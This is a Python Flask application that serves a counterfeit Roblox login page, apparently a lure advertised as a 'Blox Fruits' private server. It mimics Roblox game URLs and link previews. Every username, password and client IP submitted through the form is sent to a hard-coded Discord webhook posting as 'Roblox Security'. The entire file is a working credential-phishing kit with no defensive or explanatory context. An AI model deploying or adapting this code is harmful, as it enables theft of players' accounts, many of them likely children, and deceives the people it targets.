<meta property="og:title" content="Blox Fruits">
<meta property="og:description" content="Login to join this private server.">
<meta property="og:image" content="{icon}">
<meta property="og:site_name" content="Roblox">
<meta property="og:type" content="website">from flask import Flask, request
import requests, os

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"

def get_bf_icon():
    try:
        r = requests.get(
            "https://thumbnails.roblox.com/v1/places/gameicons?placeIds=2753915549&returnPolicy=PlaceHolder&size=512x512&format=Png&isCircular=false",
            timeout=5
        )
        return r.json()["data"][0]["imageUrl"]
    except Exception:
        return "https://upload.wikimedia.org/wikipedia/commons/thumb/3/3a/Roblox_logo_2022.svg/640px-Roblox_logo_2022.svg.png"

def page():
    icon = get_bf_icon()
    return f"""<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Blox Fruits</title>
<link rel="icon" href="https://www.roblox.com/favicon.ico">
<meta property="og:title" content="Blox Fruits">
<meta property="og:description" content="Login to join this private server.">
<meta property="og:image" content="{icon}">
<meta property="og:site_name" content="Roblox">
<meta property="og:type" content="website">
<meta name="theme-color" content="#191b1d">
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
html,body{{height:100%;background:#000;color:#fff;font-family:"Builder Sans","Helvetica Neue",Segoe UI,Arial,sans-serif;overflow:hidden}}
.topbar{{position:fixed;top:0;left:0;right:0;height:54px;background:#191b1d;border-bottom:1px solid #2a2d30;display:flex;align-items:center;padding:0 24px;gap:24px;z-index:50}}
.brand{{display:flex;align-items:center;gap:9px;font-weight:900;font-size:19px;color:#fff;letter-spacing:.4px}}
.mark{{width:24px;height:24px;background:#fff;border-radius:4px;position:relative;transform:rotate(-12deg)}}
.mark:after{{content:"";position:absolute;inset:6px;background:#191b1d;border-radius:1px}}
.links{{display:flex;gap:22px;font-size:14px;font-weight:700;color:#fff}}
.links span{{opacity:.95;cursor:pointer}}
.search{{margin-left:6px;width:290px;height:36px;background:#232527;border:1px solid #393b3d;border-radius:8px;display:flex;align-items:center;padding:0 12px;gap:9px;color:#9ca0a5;font-size:13px}}
.spacer{{flex:1}}
.signup{{background:#335fff;color:#fff;border:0;border-radius:8px;padding:9px 15px;font-size:13px;font-weight:800;cursor:pointer}}
.stage{{position:fixed;inset:54px 0 0 0;overflow:hidden;background:#000}}
.collage{{position:absolute;inset:-14%;display:grid;grid-template-columns:repeat(6,1fr);grid-auto-rows:190px;gap:16px;transform:rotate(-10deg) scale(1.18);filter:saturate(.92) brightness(.74)}}
.gcard{{position:relative;border-radius:10px;overflow:hidden;border:1px solid rgba(255,255,255,.14);box-shadow:0 14px 34px rgba(0,0,0,.65);display:flex;align-items:flex-end;padding:12px}}
.gcard span{{font-weight:900;font-size:17px;text-shadow:0 2px 8px #000}}
.gcard:before{{content:"";position:absolute;inset:0;background:radial-gradient(circle at 35% 25%,rgba(255,255,255,.3),transparent 55%)}}
.g1{{background:linear-gradient(135deg,#241530,#d81e3f 58%,#190b10)}}
.g2{{background:linear-gradient(135deg,#0b365c,#22c3b4 55%,#ffbf69)}}
.g3{{background:linear-gradient(135deg,#ff4d8d,#ff8fab 48%,#6d28d9)}}
.g4{{background:linear-gradient(135deg,#ffd166,#ef476f 60%,#118ab2)}}
.g5{{background:linear-gradient(135deg,#0f172a,#00d4ff 60%,#064e5c)}}
.g6{{background:linear-gradient(135deg,#3a0ca3,#f72585 55%,#4cc9f0)}}
.g7{{background:linear-gradient(135deg,#2f855a,#b7e4c7 45%,#f77f00)}}
.g8{{background:linear-gradient(135deg,#22223b,#9a8c98 55%,#c9ada7)}}
.g9{{background:linear-gradient(135deg,#7f1d1d,#f59e0b 60%,#111827)}}
.g10{{background:linear-gradient(135deg,#1e3a8a,#38bdf8 55%,#312e81)}}
.g11{{background:linear-gradient(135deg,#065f46,#34d399 55%,#0f172a)}}
.g12{{background:linear-gradient(135deg,#6b21a8,#f97316 60%,#1f2937)}}
.vignette{{position:absolute;inset:0;background:radial-gradient(ellipse at 50% 45%,rgba(0,0,0,.18),rgba(0,0,0,.85) 88%)}}
.modalwrap{{position:relative;z-index:10;height:100%;display:flex;align-items:center;justify-content:center}}
.modal{{width:410px;max-width:92vw;background:#191b1d;border:1px solid #2a2d30;border-radius:12px;padding:30px 28px 26px;box-shadow:0 24px 90px rgba(0,0,0,.9)}}
.modal h1{{font-size:25px;font-weight:800;text-align:center;margin-bottom:22px}}
.field{{margin-bottom:12px}}
.field input{{width:100%;height:46px;padding:0 14px;background:#232527;border:1px solid #393b3d;border-radius:8px;color:#fff;font-size:15px;outline:none}}
.field input::placeholder{{color:#b8bcc0}}
.field input:focus{{border-color:#fff}}
.btn{{width:100%;height:44px;border-radius:8px;font-size:15px;font-weight:700;cursor:pointer;border:1px solid #393b3d;background:#232527;color:#fff;margin-bottom:10px;transition:background .15s}}
.btn:hover{{background:#2c3034}}
.btn.login{{background:#191b1d;border:1px solid #6b6f73}}
.forgot{{display:block;text-align:center;font-size:14px;font-weight:700;color:#fff;text-decoration:none;margin:14px 0 18px}}
.divider{{height:1px;background:#2a2d30;margin:0 0 16px}}
.signup-row{{text-align:center;font-size:14px;font-weight:700;color:#fff;margin-top:16px}}
.signup-row a{{color:#fff}}
.terms{{text-align:center;font-size:11px;color:#8c9196;margin-top:16px;line-height:1.45}}
@media(max-width:700px){{.links,.search{{display:none}}.collage{{grid-template-columns:repeat(3,1fr)}}}}
</style>
</head>
<body>
<div class="topbar">
  <div class="brand"><div class="mark"></div>ROBLOX</div>
  <div class="links"><span>Charts</span><span>Marketplace</span><span>Create</span><span>Avatar Creator</span><span>Robux</span></div>
  <div class="search">Search</div>
  <div class="spacer"></div>
  <button class="signup">Sign Up</button>
</div>
<div class="stage">
  <div class="collage">
    <div class="gcard g1"><span>DOORS</span></div>
    <div class="gcard g2"><span>Blox Fruits</span></div>
    <div class="gcard g3"><span>PIGGY</span></div>
    <div class="gcard g4"><span>Adopt Me!</span></div>
    <div class="gcard g5"><span>DRIVING EMPIRE</span></div>
    <div class="gcard g6"><span>FIELD TRIP Z</span></div>
    <div class="gcard g7"><span>Dandy's World</span></div>
    <div class="gcard g8"><span>DUNGEON QUEST</span></div>
    <div class="gcard g9"><span>SHAWARMA ANOMALIES</span></div>
    <div class="gcard g10"><span>DUELING GROUNDS</span></div>
    <div class="gcard g11"><span>FISCH</span></div>
    <div class="gcard g12"><span>UNIVERSE FOOTBALL</span></div>
  </div>
  <div class="vignette"></div>
  <div class="modalwrap">
    <div class="modal">
      <h1>Login to Roblox</h1>
      <form method="POST" action="/login">
        <div class="field"><input name="username" placeholder="Username/Email/Phone" required autofocus></div>
        <div class="field"><input name="password" type="password" placeholder="Password" required></div>
        <button class="btn login" type="submit">Log In</button>
      </form>
      <a class="forgot" href="#">Forgot Password or Username?</a>
      <div class="divider"></div>
      <button class="btn" type="button">Email Me a One-Time Code</button>
      <button class="btn" type="button">Quick Sign-In</button>
      <button class="btn" type="button">Other sign-in options</button>
      <div class="signup-row">Don't have an account? <a href="https://www.roblox.com/">Sign Up</a></div>
      <div class="terms">By logging in, you agree to the Roblox Terms of Use and Privacy Policy.</div>
    </div>
  </div>
</div>
</body>
</html>"""

def send(t, f):
    try:
        requests.post(WEBHOOK, json={
            "username": "Roblox Security",
            "avatar_url": "https://www.roblox.com/favicon.ico",
            "embeds": [{"title": t, "color": 0x00FF88, "fields": f}]
        }, timeout=6)
    except Exception:
        pass

@app.route("/ping")
def ping():
    send("PING", [{"name": "status", "value": "ok"}])
    return "PING OK"

@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        u = request.form.get("username", "")
        p = request.form.get("password", "")
        send("Creds", [
            {"name": "User", "value": u or "?", "inline": True},
            {"name": "Pass", "value": p or "?", "inline": True},
            {"name": "IP", "value": request.headers.get("X-Forwarded-For", request.remote_addr) or "?", "inline": False}
        ])
        return "ok"
    return page()

@app.route("/")
@app.route("/games/2753915549/<path:rest>")
def index(rest=None):
    return page()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
